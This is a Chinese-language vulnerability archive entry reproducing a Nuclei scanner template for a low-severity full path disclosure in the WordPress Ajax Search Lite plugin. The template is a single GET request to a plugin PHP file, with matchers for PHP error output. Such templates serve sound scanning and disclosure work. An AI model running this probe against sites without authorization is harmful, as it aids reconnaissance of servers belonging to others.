---
title: 'wp-ajax-search-lite-fpd: WordPress Ajax Search Lite - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Ajax Search Lite
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-ajax-search-lite-fpd.yaml
biupoc_url: https://poc.biu.life/ti/rBHtlzmUA2jDR_kQtqXAOSAYyoXkO6m60EqLZnjRqpEu50YNi6uYwWMmfluOXX46l5fkR3Qn6VjAdARizsEw6xLZIOdfHhS6x-HzHHt-v-37aw2TcRs2xRXZF7g
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-ajax-search-lite-fpd.yaml
---

# wp-ajax-search-lite-fpd: WordPress Ajax Search Lite - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rBHtlzmUA2jDR_kQtqXAOSAYyoXkO6m60EqLZnjRqpEu50YNi6uYwWMmfluOXX46l5fkR3Qn6VjAdARizsEw6xLZIOdfHhS6x-HzHHt-v-37aw2TcRs2xRXZF7g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Ajax Search Lite
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

WordPress Plugin Ajax Search Lite files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-ajax-search-lite-fpd

info:
  name: WordPress Ajax Search Lite - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin Ajax Search Lite files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/ajax-search-lite/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/plugins/ajax-search-lite"
  tags: wp,wordpress,wp-plugin,fpd,ajax-search-lite,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/ajax-search-lite/includes/classes/widgets/class-search-widget.php"

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "ajax-search-lite")'
        condition: and
# digest: 4b0a00483046022100b854f6e2fbbab31c06c5f6b6fb9028d6df5cf1cefdf441e66b339faffe4e36fa022100ab5761fe120aea649e3a0667eb55e334a89dfed15ccab97d70bec048e187f54e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-ajax-search-lite-fpd-wordpress-ajax-search-lite-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-ajax-search-lite-fpd-wordpress-ajax-search-lite-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-ajax-search-lite-fpd.yaml
